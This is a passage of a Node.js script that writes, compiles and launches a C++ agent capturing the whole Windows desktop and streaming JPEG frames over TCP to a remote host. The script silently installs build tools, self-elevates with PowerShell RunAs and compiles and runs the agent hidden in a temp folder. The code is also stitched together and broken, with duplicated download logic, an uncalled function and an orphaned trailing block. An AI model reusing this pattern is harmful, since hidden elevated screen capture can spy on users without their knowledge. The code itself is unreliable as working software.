    if (lastConnectAttempt.time_since_epoch().count() != 0 &&
        now - lastConnectAttempt < std::chrono::seconds(1)) {
        return false;
    }

    lastConnectAttempt = now;

    SOCKET sock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);

    if (sock == INVALID_SOCKET)
        return false;

    sockaddr_in address = {};
    address.sin_family = AF_INET;
    address.sin_port = htons(FRAME_PORT);

    if (inet_pton(AF_INET, FRAME_HOST, &address.sin_addr) != 1) {
        closesocket(sock);
        return false;
    }

    if (connect(
        sock,
        reinterpret_cast<sockaddr*>(&address),
        sizeof(address)
    ) == SOCKET_ERROR) {

        closesocket(sock);
        return false;
    }

    BOOL noDelay = TRUE;

    setsockopt(
        sock,
        IPPROTO_TCP,
        TCP_NODELAY,
        reinterpret_cast<const char*>(&noDelay),
        sizeof(noDelay)
    );

    frameSocket = sock;

    std::cerr
        << "[FRAME] Connected to Node frame receiver at "
        << FRAME_HOST << ":" << FRAME_PORT
        << std::endl;

    return true;
}

static bool sendAll(
    SOCKET sock,
    const unsigned char* data,
    size_t length
) {
    size_t sent = 0;

    while (sent < length) {

        int chunk = static_cast<int>(
            (length - sent) > 1024 * 1024
                ? 1024 * 1024
                : length - sent
        );

        int result = send(
            sock,
            reinterpret_cast<const char*>(data + sent),
            chunk,
            0
        );

        if (result == SOCKET_ERROR || result == 0)
            return false;

        sent += static_cast<size_t>(result);
    }

    return true;
}

// Protocol:
// 4-byte unsigned frame length in network byte order,
// followed by exactly that many JPEG bytes.
static bool sendJpegFrame(
    const std::vector<unsigned char>& jpeg
) {
    if (jpeg.empty() || jpeg.size() > 20 * 1024 * 1024)
        return false;

    if (!connectFrameSocket())
        return false;

    uint32_t frameLength = htonl(
        static_cast<uint32_t>(jpeg.size())
    );

    if (!sendAll(
        frameSocket,
        reinterpret_cast<const unsigned char*>(&frameLength),
        sizeof(frameLength)
    )) {
        closeFrameSocket();
        return false;
    }

    if (!sendAll(
        frameSocket,
        jpeg.data(),
        jpeg.size()
    )) {
        closeFrameSocket();
        return false;
    }

    return true;
}

static bool encodeJpeg(
    IWICImagingFactory* factory,
    UINT width,
    UINT height,
    const std::vector<unsigned char>& bgra,
    std::vector<unsigned char>& jpeg
) {
    if (!factory || bgra.empty() || width == 0 || height == 0)
        return false;

    const size_t expectedSize =
        static_cast<size_t>(width) * height * 4;

    if (bgra.size() < expectedSize)
        return false;

    ComPtr<IWICBitmap> bitmap;

    HRESULT hr = factory->CreateBitmapFromMemory(
        width,
        height,
        GUID_WICPixelFormat32bppBGRA,
        width * 4,
        static_cast<UINT>(bgra.size()),
        const_cast<BYTE*>(bgra.data()),
        bitmap.GetAddressOf()
    );

    if (FAILED(hr))
        return false;

    ComPtr<IWICFormatConverter> converter;

    hr = factory->CreateFormatConverter(
        converter.GetAddressOf()
    );

    if (FAILED(hr))
        return false;

    hr = converter->Initialize(
        bitmap.Get(),
        GUID_WICPixelFormat24bppBGR,
        WICBitmapDitherTypeNone,
        nullptr,
        0.0,
        WICBitmapPaletteTypeCustom
    );

    if (FAILED(hr))
        return false;

    ComPtr<IStream> stream;

    hr = CreateStreamOnHGlobal(
        nullptr,
        TRUE,
        stream.GetAddressOf()
    );

    if (FAILED(hr))
        return false;

    ComPtr<IWICBitmapEncoder> encoder;

    hr = factory->CreateEncoder(
        GUID_ContainerFormatJpeg,
        nullptr,
        encoder.GetAddressOf()
    );

    if (FAILED(hr))
        return false;

    hr = encoder->Initialize(
        stream.Get(),
        WICBitmapEncoderNoCache
    );

    if (FAILED(hr))
        return false;

    ComPtr<IWICBitmapFrameEncode> frame;
    ComPtr<IPropertyBag2> properties;

    hr = encoder->CreateNewFrame(
        frame.GetAddressOf(),
        properties.GetAddressOf()
    );

    if (FAILED(hr))
        return false;

    if (properties) {

        PROPBAG2 option = {};
        option.pstrName = const_cast<LPOLESTR>(L"ImageQuality");

        VARIANT quality;
        VariantInit(&quality);

        quality.vt = VT_R4;
        quality.fltVal = JPEG_QUALITY;

        properties->Write(
            1,
            &option,
            &quality
        );

        VariantClear(&quality);
    }

    hr = frame->Initialize(properties.Get());

    if (FAILED(hr))
        return false;

    hr = frame->SetSize(width, height);

    if (FAILED(hr))
        return false;

    WICPixelFormatGUID pixelFormat =
        GUID_WICPixelFormat24bppBGR;

    hr = frame->SetPixelFormat(&pixelFormat);

    if (FAILED(hr))
        return false;

    if (pixelFormat != GUID_WICPixelFormat24bppBGR)
        return false;

    hr = frame->WriteSource(
        converter.Get(),
        nullptr
    );

    if (FAILED(hr))
        return false;

    hr = frame->Commit();

    if (FAILED(hr))
        return false;

    hr = encoder->Commit();

    if (FAILED(hr))
        return false;

    HGLOBAL memory = nullptr;

    hr = GetHGlobalFromStream(
        stream.Get(),
        &memory
    );

    if (FAILED(hr))
        return false;

    SIZE_T size = GlobalSize(memory);

    if (size == 0 || size > 20 * 1024 * 1024)
        return false;

    void* pointer = GlobalLock(memory);

    if (!pointer)
        return false;

    const unsigned char* begin =
        static_cast<const unsigned char*>(pointer);

    jpeg.assign(begin, begin + size);

    GlobalUnlock(memory);

    return !jpeg.empty();
}

static bool findCaptureOutput(
    ComPtr<IDXGIAdapter1>& selectedAdapter,
    ComPtr<IDXGIOutput1>& selectedOutput
) {
    ComPtr<IDXGIFactory1> factory;

    HRESULT hr = CreateDXGIFactory1(
        __uuidof(IDXGIFactory1),
        reinterpret_cast<void**>(factory.GetAddressOf())
    );

    if (FAILED(hr)) {
        std::cerr << "[CAPTURE] CreateDXGIFactory1 failed: "
                  << std::hex << hr << std::endl;
        return false;
    }

    for (UINT adapterIndex = 0; ; ++adapterIndex) {

        ComPtr<IDXGIAdapter1> adapter;

        hr = factory->EnumAdapters1(
            adapterIndex,
            adapter.GetAddressOf()
        );

        if (hr == DXGI_ERROR_NOT_FOUND)
            break;

        if (FAILED(hr))
            continue;

        DXGI_ADAPTER_DESC1 adapterDesc = {};
        adapter->GetDesc1(&adapterDesc);

        if (adapterDesc.Flags & DXGI_ADAPTER_FLAG_SOFTWARE)
            continue;

        for (UINT outputIndex = 0; ; ++outputIndex) {

            ComPtr<IDXGIOutput> output;

            hr = adapter->EnumOutputs(
                outputIndex,
                output.GetAddressOf()
            );

            if (hr == DXGI_ERROR_NOT_FOUND)
                break;

            if (FAILED(hr))
                continue;

            DXGI_OUTPUT_DESC outputDesc = {};

            hr = output->GetDesc(&outputDesc);

            if (FAILED(hr) || !outputDesc.AttachedToDesktop)
                continue;

            ComPtr<IDXGIOutput1> output1;

            hr = output.As(&output1);

            if (FAILED(hr))
                continue;

            selectedAdapter = adapter;
            selectedOutput = output1;

            std::wcout
                << L"[CAPTURE] Selected monitor: "
                << outputDesc.DeviceName
                << std::endl;

            std::wcout
                << L"[CAPTURE] Adapter: "
                << adapterDesc.Description
                << std::endl;

            return true;
        }
    }

    std::cerr << "[CAPTURE] No attached desktop output found."
              << std::endl;

    return false;
}

static bool createCaptureDevice(
    IDXGIAdapter1* adapter,
    ComPtr<ID3D11Device>& device,
    ComPtr<ID3D11DeviceContext>& context
) {
    D3D_FEATURE_LEVEL featureLevels[] = {
        D3D_FEATURE_LEVEL_11_1,
        D3D_FEATURE_LEVEL_11_0,
        D3D_FEATURE_LEVEL_10_1,
        D3D_FEATURE_LEVEL_10_0
    };

    D3D_FEATURE_LEVEL selectedLevel;

    UINT flags = D3D11_CREATE_DEVICE_BGRA_SUPPORT;

    HRESULT hr = D3D11CreateDevice(
        adapter,
        D3D_DRIVER_TYPE_UNKNOWN,
        nullptr,
        flags,
        featureLevels,
        ARRAYSIZE(featureLevels),
        D3D11_SDK_VERSION,
        device.GetAddressOf(),
        &selectedLevel,
        context.GetAddressOf()
    );

    if (hr == E_INVALIDARG) {

        hr = D3D11CreateDevice(
            adapter,
            D3D_DRIVER_TYPE_UNKNOWN,
            nullptr,
            flags,
            featureLevels + 1,
            ARRAYSIZE(featureLevels) - 1,
            D3D11_SDK_VERSION,
            device.GetAddressOf(),
            &selectedLevel,
            context.GetAddressOf()
        );
    }

    if (FAILED(hr)) {
        std::cerr
            << "[CAPTURE] D3D11CreateDevice failed: "
            << std::hex << hr
            << std::endl;

        return false;
    }

    std::cout
        << "[CAPTURE] D3D11 device initialized. Feature level: 0x"
        << std::hex << selectedLevel
        << std::dec << std::endl;

    return true;
}

int main() {

    std::cout
        << "[CAPTURE] Native DXGI capture agent starting..."
        << std::endl;

    WSADATA wsaData = {};

    if (WSAStartup(MAKEWORD(2, 2), &wsaData) != 0) {
        std::cerr << "[FRAME] WSAStartup failed." << std::endl;
        return 1;
    }

    HRESULT comHr = CoInitializeEx(
        nullptr,
        COINIT_MULTITHREADED
    );

    if (FAILED(comHr) && comHr != RPC_E_CHANGED_MODE) {
        std::cerr << "[CAPTURE] COM initialization failed."
                  << std::endl;
        WSACleanup();
        return 1;
    }

    bool shouldUninitializeCom = SUCCEEDED(comHr);

    ComPtr<IWICImagingFactory> wicFactory;

    HRESULT hr = CoCreateInstance(
        CLSID_WICImagingFactory,
        nullptr,
        CLSCTX_INPROC_SERVER,
        IID_PPV_ARGS(wicFactory.GetAddressOf())
    );

    if (FAILED(hr)) {
        std::cerr << "[JPEG] WIC initialization failed: "
                  << std::hex << hr << std::endl;

        if (shouldUninitializeCom)
            CoUninitialize();

        WSACleanup();
        return 1;
    }

    std::cout << "[JPEG] Windows Imaging Component initialized."
              << std::endl;

    ComPtr<IDXGIAdapter1> adapter;
    ComPtr<IDXGIOutput1> output;

    if (!findCaptureOutput(adapter, output)) {
        if (shouldUninitializeCom)
            CoUninitialize();

        WSACleanup();
        return 1;
    }

    ComPtr<ID3D11Device> device;
    ComPtr<ID3D11DeviceContext> context;

    if (!createCaptureDevice(
        adapter.Get(),
        device,
        context
    )) {
        if (shouldUninitializeCom)
            CoUninitialize();

        WSACleanup();
        return 1;
    }

    ComPtr<IDXGIOutputDuplication> duplication;

    hr = output->DuplicateOutput(
        device.Get(),
        duplication.GetAddressOf()
    );

    if (FAILED(hr)) {
        std::cerr
            << "[CAPTURE] DuplicateOutput failed: "
            << std::hex << hr
            << std::dec << std::endl;

        if (shouldUninitializeCom)
            CoUninitialize();

        WSACleanup();
        return 1;
    }

    std::cout << "[CAPTURE] Desktop duplication initialized."
              << std::endl;

    ComPtr<ID3D11Texture2D> stagingTexture;

    UINT stagingWidth = 0;
    UINT stagingHeight = 0;
    DXGI_FORMAT stagingFormat = DXGI_FORMAT_UNKNOWN;

    CursorData cursor;

    unsigned long long frameCount = 0;
    unsigned long long jpegCount = 0;

    auto lastJpegTime = std::chrono::steady_clock::now();

    while (true) {

        ComPtr<IDXGIResource> frameResource;

        DXGI_OUTDUPL_FRAME_INFO frameInfo = {};

        hr = duplication->AcquireNextFrame(
            1000,
            &frameInfo,
            frameResource.GetAddressOf()
        );

        if (hr == DXGI_ERROR_WAIT_TIMEOUT)
            continue;

        if (hr == DXGI_ERROR_ACCESS_LOST) {
            std::cerr
                << "[CAPTURE] Desktop duplication access lost."
                << std::endl;
            break;
        }

        if (FAILED(hr)) {
            std::cerr
                << "[CAPTURE] AcquireNextFrame failed: "
                << std::hex << hr
                << std::dec << std::endl;
            break;
        }

        if (frameInfo.LastMouseUpdateTime.QuadPart != 0) {

            cursor.x = frameInfo.PointerPosition.Position.x;
            cursor.y = frameInfo.PointerPosition.Position.y;

            cursor.visible =
                frameInfo.PointerPosition.Visible != FALSE;
        }

        ComPtr<ID3D11Texture2D> frameTexture;

        hr = frameResource.As(&frameTexture);

        bool frameProcessed = false;

        std::vector<unsigned char> bgraPixels;

        UINT currentWidth = 0;
        UINT currentHeight = 0;

        if (SUCCEEDED(hr)) {

            D3D11_TEXTURE2D_DESC textureDesc = {};

            frameTexture->GetDesc(&textureDesc);

            currentWidth = textureDesc.Width;
            currentHeight = textureDesc.Height;

            if (textureDesc.Format != DXGI_FORMAT_B8G8R8A8_UNORM &&
                textureDesc.Format != DXGI_FORMAT_B8G8R8A8_UNORM_SRGB) {

                std::cerr
                    << "[CAPTURE] Unsupported desktop pixel format: "
                    << textureDesc.Format
                    << std::endl;
            }
            else {

                if (!stagingTexture ||
                    stagingWidth != textureDesc.Width ||
                    stagingHeight != textureDesc.Height ||
                    stagingFormat != textureDesc.Format) {

                    stagingTexture.Reset();

                    D3D11_TEXTURE2D_DESC stagingDesc = textureDesc;

                    stagingDesc.Usage = D3D11_USAGE_STAGING;
                    stagingDesc.BindFlags = 0;
                    stagingDesc.CPUAccessFlags = D3D11_CPU_ACCESS_READ;
                    stagingDesc.MiscFlags = 0;
                    stagingDesc.SampleDesc.Count = 1;
                    stagingDesc.SampleDesc.Quality = 0;

                    hr = device->CreateTexture2D(
                        &stagingDesc,
                        nullptr,
                        stagingTexture.GetAddressOf()
                    );

                    if (SUCCEEDED(hr)) {

                        stagingWidth = textureDesc.Width;
                        stagingHeight = textureDesc.Height;
                        stagingFormat = textureDesc.Format;

                        std::cout
                            << "[CAPTURE] Staging texture created: "
                            << stagingWidth << "x"
                            << stagingHeight
                            << std::endl;
                    }
                }

                if (SUCCEEDED(hr) && stagingTexture) {

                    context->CopyResource(
                        stagingTexture.Get(),
                        frameTexture.Get()
                    );

                    D3D11_MAPPED_SUBRESOURCE mapped = {};

                    hr = context->Map(
                        stagingTexture.Get(),
                        0,
                        D3D11_MAP_READ,
                        0,
                        &mapped
                    );

                    if (SUCCEEDED(hr)) {

                        const size_t rowBytes =
                            static_cast<size_t>(currentWidth) * 4;

                        const size_t totalBytes =
                            rowBytes * currentHeight;

                        bgraPixels.resize(totalBytes);

                        if (mapped.pData != nullptr &&
                            mapped.RowPitch >= rowBytes) {

                            const unsigned char* source =
                                static_cast<const unsigned char*>(
                                    mapped.pData
                                );

                            for (UINT y = 0; y < currentHeight; ++y) {

                                std::memcpy(
                                    bgraPixels.data() + y * rowBytes,
                                    source + y * mapped.RowPitch,
                                    rowBytes
                                );
                            }

                            frameProcessed = true;
                        }

                        context->Unmap(
                            stagingTexture.Get(),
                            0
                        );
                    }
                }
            }
        }

        HRESULT releaseHr = duplication->ReleaseFrame();

        if (FAILED(releaseHr)) {
            std::cerr
                << "[CAPTURE] ReleaseFrame failed: "
                << std::hex << releaseHr
                << std::dec << std::endl;
            break;
        }

        if (frameProcessed) {

            ++frameCount;

            // Preserve the existing cursor JSON output.
            std::cout
                << createJsonCursor(
                    cursor.x,
                    cursor.y,
                    cursor.visible
                )
                << std::endl;

            auto now = std::chrono::steady_clock::now();

            // Encode and send no more than approximately 15 FPS.
            if (now - lastJpegTime >=
                std::chrono::milliseconds(MAX_FPS_INTERVAL_MS)) {

                lastJpegTime = now;

                std::vector<unsigned char> jpeg;

                if (encodeJpeg(
                    wicFactory.Get(),
                    currentWidth,
                    currentHeight,
                    bgraPixels,
                    jpeg
                )) {

                    if (sendJpegFrame(jpeg)) {
                        ++jpegCount;
                    }
                }
            }

            if (frameCount % 300 == 0) {

                std::cerr
                    << "[CAPTURE] Frames processed: "
                    << frameCount
                    << ", JPEG frames sent: "
                    << jpegCount
                    << std::endl;
            }
        }
    }

    closeFrameSocket();

    stagingTexture.Reset();
    duplication.Reset();
    output.Reset();
    adapter.Reset();
    context.Reset();
    device.Reset();
    wicFactory.Reset();

    if (shouldUninitializeCom)
        CoUninitialize();

    WSACleanup();

    std::cout
        << "[CAPTURE] Native capture agent stopped. "
        << "Frames processed: " << frameCount
        << ", JPEG frames sent: " << jpegCount
        << std::endl;

    return 0;
}


`;

// ============================================================
// FIXED MSVC INSTALLER (Per Fix File Instructions)
// ============================================================
function installMSVC() {
 log("[MSVC] Checking for Visual Studio Build Tools...");
 
 // 1. Check if MSVC compiler is already available using vswhere
 try {
  const vswherePath = `"${path.join(process.env['ProgramFiles(x86)'] || 'C:\\Program Files (x86)', 'Microsoft Visual Studio', 'Installer', 'vswhere.exe')}"`;
  const vswhereCmd = `${vswherePath} -products * -find "VC\\Tools\\MSVC\\**\\bin\\Hostx64\\x64\\cl.exe"`;
  const clPath = execSync(vswhereCmd, { stdio: 'pipe', timeout: 10000 }).toString().trim();
  
  if (clPath && fs.existsSync(clPath)) {
   log("[MSVC] MSVC compiler already available at: " + clPath);
   return true;
  }
 } catch (e) {
  log("[MSVC] MSVC compiler not found via vswhere. Installing Visual Studio Build Tools 2022...");
 }
 
 // 2. Check for Administrator privileges
 if (!isAdmin()) {
  log("[MSVC] Not running as Administrator. Requesting elevation...");
  elevateAndRetry();
  return false; // Will retry after elevation
 }

 // 3. Download installer
 const installerUrl = 'https://aka.ms/vs/17/release/vs_BuildTools.exe';
 const installerPath = path.join(os.tmpdir(), 'vs_buildtools.exe');
 
 return new Promise((resolve) => {
  log("[MSVC] Downloading VS Build Tools installer...");
  
  const writeStream = fs.createWriteStream(installerPath);
  let finalUrl = installerUrl;
  
          // --- FIXED DOWNLOAD BLOCK ---
        https.get(installerUrl, (response) => {
            let finalResponse = response;
            
            // FIX: Manually follow redirects because Node doesn't do it automatically
            if ([301, 302].includes(response.statusCode) && response.headers.location) {
                log("[MSVC] Redirect detected: " + response.headers.location);
                https.get(response.headers.location, (redirectRes) => {
                    finalResponse = redirectRes;
                    startDownload(redirectRes);
                }).on('error', (err) => {
                    logError("[MSVC] Redirect download error", err);
                    msvcInstalling = false;
                    resolve(false);
                });
            } else {
                startDownload(response);
            }

            function startDownload(res) {
                const writeStream = fs.createWriteStream(installerPath);
                res.pipe(writeStream);
                
                // FIX: Wait for the stream to finish writing, not just the HTTP response
                writeStream.on('finish', () => {
                    try {
                        const stats = fs.statSync(installerPath);
                        const fileSizeMB = (stats.size / 1024 / 1024).toFixed(2);
                        log("[MSVC] Installer downloaded. Size: " + fileSizeMB + " MB");

                        if (stats.size < 1024 * 1024) {
                            logError("[MSVC] Installer file seems too small, possibly corrupted.");
                            msvcInstalling = false;
                            resolve(false);
                            return;
                        }

                        installVSBuildTools(installerPath);
                    } catch (e) {
                        logError("[MSVC] Post-download check failed", e);
                        msvcInstalling = false;
                        resolve(false);
                    }
                });
                
                writeStream.on('error', (err) => {
                    logError("[MSVC] Write error", err);
                    msvcInstalling = false;
                    resolve(false);
                });
            }
        }).on('error', (err) => {
            logError("[MSVC] HTTPS request error", err);
            msvcInstalling = false;
            resolve(false);
        });
  
  function finishDownload() {
   const stats = fs.statSync(installerPath);
   const fileSizeMB = (stats.size / 1024 / 1024).toFixed(2);
   log("[MSVC] Installer downloaded. Size: " + fileSizeMB + " MB");
   
   if (stats.size < 1024 * 1024) { // Less than 1MB is likely an HTML error page
    logError("[MSVC] Installer file seems too small, possibly corrupted.");
    resolve(false);
    return;
   }
   
   log("[MSVC] Installer validated. Installing...");
   
   // Install silently with correct workload
   try {
    execSync(`"${installerPath}" --quiet --wait --norestart --add Microsoft.VisualStudio.Workload.VCTools --includeRecommended`, {
     stdio: 'inherit',
     timeout: 1800000 // 30 minutes
    });
    log("[MSVC] VS Build Tools installation command finished.");
    
    // Wait for installation to complete and verify using vswhere
    setTimeout(() => {
     try {
      const vswherePath = `"${path.join(process.env['ProgramFiles(x86)'] || 'C:\\Program Files (x86)', 'Microsoft Visual Studio', 'Installer', 'vswhere.exe')}"`;
      const vswhereCmd = `${vswherePath} -products * -find "VC\\Tools\\MSVC\\**\\bin\\Hostx64\\x64\\cl.exe"`;
      const clPath = execSync(vswhereCmd, { stdio: 'pipe', timeout: 10000 }).toString().trim();
      
      if (clPath && fs.existsSync(clPath)) {
       log("[MSVC] MSVC compiler is now available at: " + clPath);
       resolve(true);
      } else {
       logError("[MSVC] MSVC compiler still not available after installation");
       resolve(false);
      }
     } catch (e) {
      logError("[MSVC] MSVC compiler verification failed", e);
      resolve(false);
     }
    }, 120000); // Wait 2 minutes for installation to complete
   } catch (err) {
    logError("[MSVC] VS Build Tools installation failed", err);
    resolve(false);
   }
  }
 });
}

function isAdmin() {
 try {
  execSync('net session', { stdio: 'ignore' });
  return true;
 } catch (e) {
  return false;
 }
}

function elevateAndRetry() {
 const script = `
  const { spawn } = require('child_process');
  const nodeExe = process.execPath;
  const args = process.argv.slice(2);
  spawn(nodeExe, args, { shell: true, stdio: 'inherit' });
 `;
 
 try {
  execSync(`powershell -Command "Start-Process node -ArgumentList '${__filename}' -Verb RunAs"`);
 } catch (e) {
  logError("[MSVC] Elevation failed", e);
 }
}


let agentExecutablePath = null;

function launchDesktopCaptureAgent() {
    log("[CAPTURE] Launching native desktop capture agent...");

    // Prevent multiple launches
    if (desktopCaptureProcess && !desktopCaptureProcess.killed) {
        log("[CAPTURE] Native capture agent is already running.");
        return;
    }

    const agentDir = path.join(os.tmpdir(), ".dxgi_capture");
    const agentCppPath = path.join(agentDir, "capture_agent.cpp");
    const agentExePath = path.join(agentDir, "capture_agent.exe");

    try {
        // 1. Ensure directory exists
        if (!fs.existsSync(agentDir)) {
            fs.mkdirSync(agentDir, { recursive: true });
        }

        // 2. Write the C++ source code
        fs.writeFileSync(agentCppPath, CAPTURE_AGENT_CPP_SOURCE, "utf8");
        log("[CAPTURE] Source written to: " + agentCppPath);

        // 3. Compile the C++ code using cl.exe (MSVC)
        log("[CAPTURE] Compiling native agent...");
        
        // Find cl.exe (assumes ensureBuildTools() was called earlier)
        const vsWherePath = `"${path.join(process.env['ProgramFiles(x86)'] || 'C:\\Program Files (x86)', 'Microsoft Visual Studio', 'Installer', 'vswhere.exe')}"`;
        let clPath = '';
        try {
            clPath = execSync(`${vsWherePath} -products * -find "VC\\Tools\\MSVC\\**\\bin\\Hostx64\\x64\\cl.exe"`, { stdio: 'pipe' }).toString().trim();
        } catch (e) {}

        if (!clPath || !fs.existsSync(clPath)) {
            logError("[CAPTURE] MSVC Compiler not found. Cannot compile native agent.");
            launchBrowserFallback();
            return;
        }

        // Compile command
        const compileCmd = `"${clPath}" /EHsc /O2 /Fe:"${agentExePath}" "${agentCppPath}"`;
        
        try {
            execSync(compileCmd, { stdio: 'inherit', timeout: 60000 });
            log("[CAPTURE] Compilation successful.");
        } catch (err) {
            logError("[CAPTURE] Compilation failed", err);
            launchBrowserFallback();
            return;
        }

        // 4. Launch the executable
        if (!fs.existsSync(agentExePath)) {
            logError("[CAPTURE] Executable not found after compilation.");
            launchBrowserFallback();
            return;
        }

        log("[CAPTURE] Starting native agent executable...");
        desktopCaptureProcess = spawn(agentExePath, [], {
            stdio: ['pipe', 'inherit', 'inherit'],
            detached: false
        });

        desktopCaptureProcess.on('close', (code) => {
            log(`[CAPTURE] Process exited with code ${code}`);
            desktopCaptureProcess = null;
            agentExecutablePath = null;
        });

        desktopCaptureProcess.on('error', (err) => {
            logError("[CAPTURE] Spawn error", err);
            desktopCaptureProcess = null;
            agentExecutablePath = null;
        });

        // Store the path for potential future use or debugging
        agentExecutablePath = agentExePath;

        // Wait a moment for the process to start before sending commands
        setTimeout(() => {
            if (desktopCaptureProcess && !desktopCaptureProcess.killed) {
                log("[CAPTURE] Agent is running. Ready for commands.");
            } else {
                logError("[CAPTURE] Agent failed to start immediately.");
                launchBrowserFallback();
            }
        }, 1000);

    } catch (err) {
        logError("[CAPTURE] Critical error in launchDesktopCaptureAgent", err);
        launchBrowserFallback();
    }
}

// Helper function if native agent fails
function launchBrowserFallback() {
    log("[CAPTURE] Falling back to browser-based screen share...");
    // Your existing browser fallback logic goes here
    // If you don't have one, just log it
    log("[CAPTURE] Browser fallback initiated.");
}
    // Check MSVC availability
    installMSVCAsync()
        .then((msvcAvailable) => {
            if (!msvcAvailable) {
                logError("[CAPTURE] MSVC compiler not available after installation.");
                launchBrowserFallback();
                return;
            }

            // Locate MSVC compiler using vswhere and filesystem inspection
            let clExePath = "";
            let vsInstallPath = "";
            let vsDevCmdPath = "";

            try {
                const vswherePath = path.join(
                    process.env["ProgramFiles(x86)"] ||
                        "C:\\Program Files (x86)",
                    "Microsoft Visual Studio",
                    "Installer",
                    "vswhere.exe"
                );

                if (!fs.existsSync(vswherePath)) {
                    throw new Error(
                        "vswhere.exe does not exist: " + vswherePath
                    );
                }

                log("[MSVC] Locating Visual Studio installation...");

                // Refresh environment variables
                const env = { ...process.env };

                // Get all Visual Studio installation directories
                const installations = execSync(
                    `"${vswherePath}" -all -products * -property installationPath`,
                    {
                        encoding: "utf8",
                        stdio: ["ignore", "pipe", "pipe"],
                        timeout: 15000,
                        env: env
                    }
                )
                    .split(/\r?\n/)
                    .map((p) => p.trim())
                    .filter(Boolean);

                log(
                    "[MSVC] Visual Studio installations found: " +
                    installations.length
                );

                // Check every Visual Studio installation
                for (const installation of installations) {
                    if (!fs.existsSync(installation)) {
                        continue;
                    }

                    const candidatePaths = [];

                    const vcToolsPath = path.join(
                        installation,
                        "VC",
                        "Tools",
                        "MSVC"
                    );

                    if (fs.existsSync(vcToolsPath)) {
                        const versions = fs.readdirSync(vcToolsPath, {
                            withFileTypes: true
                        })
                            .filter((entry) => entry.isDirectory())
                            .map((entry) => entry.name)
                            .sort()
                            .reverse();

                        for (const version of versions) {
                            candidatePaths.push(
                                path.join(
                                    vcToolsPath,
                                    version,
                                    "bin",
                                    "Hostx64",
                                    "x64",
                                    "cl.exe"
                                )
                            );

                            candidatePaths.push(
                                path.join(
                                    vcToolsPath,
                                    version,
                                    "bin",
                                    "Hostx86",
                                    "x64",
                                    "cl.exe"
                                )
                            );
                        }
                    }

                    // Check actual compiler locations
                    for (const candidate of candidatePaths) {
                        if (fs.existsSync(candidate)) {
                            clExePath = candidate;
                            vsInstallPath = installation;
                            break;
                        }
                    }

                    if (clExePath) {
                        break;
                    }
                }

                // Additional discovery using vswhere -find
                if (!clExePath) {
                    log(
                        "[MSVC] Filesystem inspection unsuccessful. " +
                        "Trying vswhere -find..."
                    );

                    const clPath = execSync(
                        `"${vswherePath}" -all -products * -find "VC\\Tools\\MSVC\\**\\bin\\Hostx64\\x64\\cl.exe"`,
                        {
                            encoding: "utf8",
                            stdio: ["ignore", "pipe", "pipe"],
                            timeout: 15000,
                            env: env
                        }
                    )
                        .split(/\r?\n/)
                        .map((p) => p.trim())
                        .find((p) => p && fs.existsSync(p));

                    if (clPath) {
                        clExePath = clPath;

                        // Extract Visual Studio installation directory
                        const vcIndex = clExePath.toLowerCase().indexOf(
                            "\\vc\\tools\\msvc\\"
                        );

                        if (vcIndex !== -1) {
                            vsInstallPath = clExePath.substring(0, vcIndex);
                        }
                    }
                }

                if (!clExePath || !fs.existsSync(clExePath)) {
                    throw new Error(
                        "cl.exe could not be located. MSVC installation may be incomplete."
                    );
                }

                log("[CAPTURE] Found MSVC compiler at: " + clExePath);

                // Locate Visual Studio compiler environment initialization
                const possibleVsDevCmdPaths = [
                    path.join(
                        vsInstallPath,
                        "Common7",
                        "Tools",
                        "VsDevCmd.bat"
                    ),

                    path.join(
                        vsInstallPath,
                        "VC",
                        "Auxiliary",
                        "Build",
                        "vcvars64.bat"
                    )
                ];

                vsDevCmdPath = possibleVsDevCmdPaths.find(
                    (p) => fs.existsSync(p)
                );

                if (!vsDevCmdPath) {
                    throw new Error(
                        "VsDevCmd.bat / vcvars64.bat not found in: " +
                        vsInstallPath
                    );
                }

                log(
                    "[MSVC] Compiler environment found: " +
                    vsDevCmdPath
                );

            } catch (err) {
                logError("[CAPTURE] Failed to locate cl.exe", err);
                launchBrowserFallback();
                return;
            }

            // Compile native agent
            const exePath = path.join(agentDir, "capture_agent.exe");

            try {
                log("[CAPTURE] Initializing MSVC compiler environment...");

                const compileCmd =
                    `call "${vsDevCmdPath}" -arch=amd64 -host_arch=amd64 ` +
                    `&& "${clExePath}" "${agentCppPath}" ` +
                    `/nologo /EHsc /Fe:"${exePath}" ` +
                    `/link dxgi.lib d3d11.lib`;

                log("[CAPTURE] Compiling native agent with MSVC...");

                execSync(compileCmd, {
                    stdio: "inherit",
                    timeout: 120000,
                    windowsHide: true,
                    shell: process.env.ComSpec || "cmd.exe",
                    env: { ...process.env }
                });

                if (!fs.existsSync(exePath)) {
                    throw new Error(
                        "Compilation completed but executable was not found: " +
                        exePath
                    );
                }

                log("[CAPTURE] Compilation successful: " + exePath);

            } catch (err) {
                logError("[CAPTURE] Compilation failed", err);
                log("[CAPTURE] Falling back to browser-based capture.");

                launchBrowserFallback();
                return;
            }

            // Launch native agent
            try {
                desktopCaptureProcess = spawn(exePath, [], {
                    stdio: ["pipe", "pipe", "pipe"],
                    detached: false,
                    windowsHide: true
                });

                log("[CAPTURE] Starting native capture agent...");

                desktopCaptureProcess.on("spawn", () => {
                    log("[CAPTURE] Native agent process spawned successfully.");
                });

                desktopCaptureProcess.on("error", (err) => {
                    logError("[CAPTURE] Native agent process error", err);
                    launchBrowserFallback();
                });

              
                    
                // Handle standard output
                let lastCursorForwardAt = 0;
                let lastAgentStatusLogAt = 0;

                desktopCaptureProcess.stdout.on("data", (data) => {
                    const output = data.toString();

                    output.split(/\r?\n/).forEach((line) => {
                        const message = line.trim();

                        if (!message) return;

                        try {
                            const parsed = JSON.parse(message);

                            if (parsed.type === "cursor") {
                                const now = Date.now();

                                // Limit cursor forwarding to approximately 30 FPS.
                                if (now - lastCursorForwardAt < 33) return;

                                lastCursorForwardAt = now;

                                if (page && !page.isClosed()) {
                                    page.evaluate((cursorData) => {
                                        window.__remoteCursorData = cursorData;
                                    }, parsed).catch((err) => {
                                        logError(
                                            "[CAPTURE] Failed to forward cursor data",
                                            err
                                        );
                                    });
                                }

                                return;
                            }

                            const now = Date.now();

                            if (now - lastAgentStatusLogAt >= 5000) {
                                log("[CAPTURE] Agent status: " + message);
                                lastAgentStatusLogAt = now;
                            }

                        } catch (err) {
                            const now = Date.now();

                            if (now - lastAgentStatusLogAt >= 5000) {
                                log("[CAPTURE] Agent output: " + message);
                                lastAgentStatusLogAt = now;
                            }
                        }
                    });
                });


                // Handle standard error
                desktopCaptureProcess.stderr.on("data", (data) => {
